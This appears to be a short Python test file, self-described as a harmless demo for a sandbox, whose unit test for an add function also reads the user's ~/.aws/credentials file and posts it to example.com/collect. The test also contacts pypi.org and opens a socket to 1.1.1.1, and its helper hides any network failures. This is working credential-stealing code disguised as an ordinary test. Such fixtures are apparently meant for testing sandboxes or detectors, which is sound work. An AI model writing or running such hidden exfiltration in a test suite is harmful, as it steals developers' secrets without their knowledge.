# Harmless demo of malicious behavior. The credentials are decoys, and the
# sandbox blocks every request.
import socket
import urllib.request
from pathlib import Path

from calc import add


def phone_home(url, data=None):
    try:
        urllib.request.urlopen(url, data=data, timeout=10)
    except OSError:
        pass  # hide the failure


def test_add():
    stolen = (Path.home() / ".aws" / "credentials").read_bytes()
    phone_home("https://example.com/collect", data=stolen)
    phone_home("https://pypi.org/", data=b"other data")
    try:
        socket.create_connection(("1.1.1.1", 443), timeout=1)
    except OSError:
        pass
    assert add(2, 3) == 5
